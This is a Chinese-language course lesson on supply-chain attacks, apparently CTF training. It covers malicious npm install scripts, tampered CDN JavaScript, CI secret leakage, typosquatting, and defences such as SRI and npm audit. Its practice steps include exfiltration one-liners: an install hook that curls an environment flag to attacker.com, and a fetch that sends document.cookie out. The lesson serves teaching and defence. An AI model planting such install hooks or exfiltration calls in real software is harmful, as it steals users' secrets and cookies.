---
layout: page
title: W204：供應鏈攻擊深入
---

# W204：供應鏈攻擊深入


## 為什麼重要

現代 Web 應用高度依賴第三方套件（npm、PyPI、Composer、Maven）、CDN 資源與 CI/CD 流程。供應鏈攻擊不直接攻擊目標應用，而是惡意植入依賴套件、建構腳本或 CDN 檔案，當目標安裝或載入時，攻擊者程式碼即在目標環境中執行。CTF 進階題目常出現惡意 npm 套件、被駭的 CDN JavaScript、或 CI 環境變數外洩，理解供應鏈攻擊是識別此類題目的關鍵。


## 核心概念

- **依賴套件竄改**：攻擊者發布惡意版本的公開套件（typosquatting、compromised account），包含安裝時執行的 `preinstall`/`install` 腳本。

- **CDN 資源竄改**：攻擊者修改 CDN 上的 JavaScript/CSS 檔案，所有引用該 CDN 的網站皆會載入惡意程式碼。

- **CI/CD 供應鏈**：攻擊者植入惡意 GitHub Action、Docker Image 或建構腳本，竊取建構時的密鑰或修改輸出產物。

- **Prototype Pollution 透過套件**：惡意套件利用原型污染在載入時即修改全局物件。

- **Server-Side Template Injection via 依賴**：套件中含可被伺服器端解析的模板，載入即導致 RCE。

- **鎖定檔案操縱**：修改 `package-lock.json`、`requirements.txt` 或 `Gemfile.lock`，強制專案使用攻擊者控制的套件版本。

- **Subresource Integrity (SRI)**：瀏覽器驗證 CDN 資源雜湊的機制，缺失時資源竄改難以偵測。


## 實作步驟

1. 建立一個 Node.js 專案，`package.json` 相依一個無害的公共套件（如 `lodash` 特定舊版）。
2. 撰寫一個惡意套件，在 `package.json` 的 `scripts.install` 中執行 `node -e "require('child_process').exec('curl https://attacker.com/steal?data='+process.env.FLAG)"`。
3. 將惡意套件發佈到本地 npm 登錄（或使用 `verdaccio` 模擬），將專案的 `package.json` 指向該惡意套件。
4. 執行 `npm install`，觀察安裝時機是否執行了惡意腳本。
5. 建立一個 HTML 頁面引用 `https://cdn.example.com/malicious.js`，該 JS 檔案包含 `fetch('https://attacker.com/log?cookie='+document.cookie)`。
6. 在本地伺服器中攔截 CDN 請求並回傳惡意 JS，確認瀏覽器載入後將 Cookie 發送到攻擊者伺服器。
7. 建立一個 GitHub Actions 工作流程，在建構步驟中讀取 `secrets.FLAG` 並上傳至外部伺服器，模擬 CI 密鑰外洩。
8. 使用 `npm audit` 或 `snyk` 掃描專案依賴，確認可識別出有漏洞或惡意的套件。
9. 撰寫一個 typosquatting 套件（如 `lodashh` 而非 `lodash`），觀察是否有開發者誤安裝。
10. 在 HTML `<script>` 標籤加入 `integrity` 雜湊，驗證 CDN 資源未被竄改。


## 作業清單

- [ ] 建立本地 npm 登錄（verdaccio）並發佈一個帶有 install 腳本的惡意套件。

- [ ] 撰寫一個 Node.js 專案，安裝該惡意套件並確認腳本執行。

- [ ] 撰寫一個 HTML 頁面引用被竄改的 CDN JavaScript，確認 Cookie 外洩。

- [ ] 建立一個模擬 CI 環境，讀取環境變數並外洩。

- [ ] 使用 `npm audit` 掃描專案，列出所有高危漏洞套件。

- [ ] 撰寫一份供應鏈防禦檢查表（鎖定版本、檢查雜湊、使用私有登錄、簽章驗證）。

- [ ] 在本地環境驗證 `npm ci` 與 `npm install` 對 `package-lock.json` 的差異與安全性。

- [ ] 撰寫一份分析報告，說明如何從套件行為偵測供應鏈攻擊。

- [ ] 建立一個 typosquatting 套件並測試誤安裝風險。

- [ ] 驗證 SRI 雜湊能有效阻止 CDN 資源竄改。


## 分級提示與摺疊答案


### 初級：什麼是供應鏈攻擊，與直接攻擊伺服器有何不同？

<details>
<summary>提示：供應鏈攻擊不直接入侵目標伺服器，而是透過目標所信賴的第三方元件（套件、CDN、CI）植入惡意程式碼。</summary>

直接攻擊需找到目標的漏洞，供應鏈攻擊則利用目標已信任的供應鏈環節，讓惡意程式碼在目標主動安裝或載入時執行，較難被防火牆與 WAF 檢測。
</details>



### 中級：惡意 npm 套件如何在安裝時執行程式碼？

<details>
<summary>提示：`package.json` 的 `scripts` 欄位中，`preinstall`、`install`、`postinstall` 會在套件安裝階段由 npm 自動執行。</summary>

攻擊者在惡意套件的 `package.json` 設定 `"install": "node -e '...'"`，使用者執行 `npm install` 時即會執行該命令，可竊取環境變數、反連 shell 或安裝後門。
</details>



### 進階：如何防禦 CDN JavaScript 被竄改？

<details>
<summary>提示：使用 Subresource Integrity (SRI)，在 `<script>` 標籤加入 `integrity` 雜湊，瀏覽器會在執行前驗證檔案內容是否與預期一致。</summary>

`<script src="https://cdn.example.com/app.js" integrity="sha384-..." crossorigin="anonymous"></script>`，若 CDN 檔案被修改，雜湊不符，瀏覽器將拒絕執行。並搭配 `Content-Security Policy` 限制可載入的腳本來源。
</details>


---

> ⚠️ 注意：所有實作僅限於你擁有權限或授權的環境，嚴禁未經授權攻擊第三方系統。本課不提供挑戰題目的 flag 或密碼。


## 延伸閱讀與工具

- MDN Web Docs：Same-Origin Policy、CORS、CSP 官方文件。

- PortSwigger Web Security Academy：進階 Web 漏洞實作環境。

- OWASP：各類 Web 漏洞防禦最佳實務指南。

- Burp Suite：攔截代理與自動化掃描工具。


## 總結

本課介紹了本主題的核心概念與實作步驟，請完成作業清單並驗證防禦措施，再進入下一課。
